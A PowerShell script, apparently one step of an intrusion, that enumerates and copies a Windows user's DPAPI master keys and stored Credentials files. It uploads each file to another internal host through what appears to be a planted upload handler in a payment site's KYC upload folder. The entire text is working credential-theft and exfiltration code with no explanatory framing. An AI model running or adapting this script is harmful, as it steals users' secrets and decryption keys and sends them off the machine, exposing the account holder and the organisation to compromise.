$ErrorActionPreference='Continue'
$W='ws03'; $U='d.okafor'; $R="C:\Users\$U"; $P='C:\Temp\push'; New-Item -ItemType Directory -Force $P | Out-Null
$wc=New-Object Net.WebClient
"=== PROT"
Get-ChildItem -Force "$R\AppData\Roaming\Microsoft\Protect" -Recurse -File -EA 0 | % { "$($_.Length)|$($_.FullName)" }
"=== CRED"
Get-ChildItem -Force "$R\AppData\Local\Microsoft\Credentials","$R\AppData\Roaming\Microsoft\Credentials" -Recurse -File -EA 0 | % { "$($_.Length)|$($_.FullName)" }
$srcs=@()
$srcs += (Get-ChildItem -Force "$R\AppData\Roaming\Microsoft\Protect" -Recurse -File -EA 0)
$srcs += (Get-ChildItem -Force "$R\AppData\Local\Microsoft\Credentials" -Recurse -File -EA 0)
$srcs += (Get-ChildItem -Force "$R\AppData\Roaming\Microsoft\Credentials" -Recurse -File -EA 0)
"COUNT=" + $srcs.Count
foreach($f in $srcs){
  $n="i230_$W" + '__' + (($f.FullName.Replace($R+'\','')) -replace '\\','__' -replace ' ','_')
  $t="$P\$n"
  & cmd.exe /c "copy /b /y `"$($f.FullName)`" `"$t`"" 2>&1 | Out-Null
  if((Get-Item $t -EA 0).Length -gt 0){ try{ $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+$n, $t) | Out-Null; "UP $((Get-Item $t).Length) $n" } catch { "UPERR $n" } } else { "COPYFAIL $($f.FullName)" }
}
"=== END"
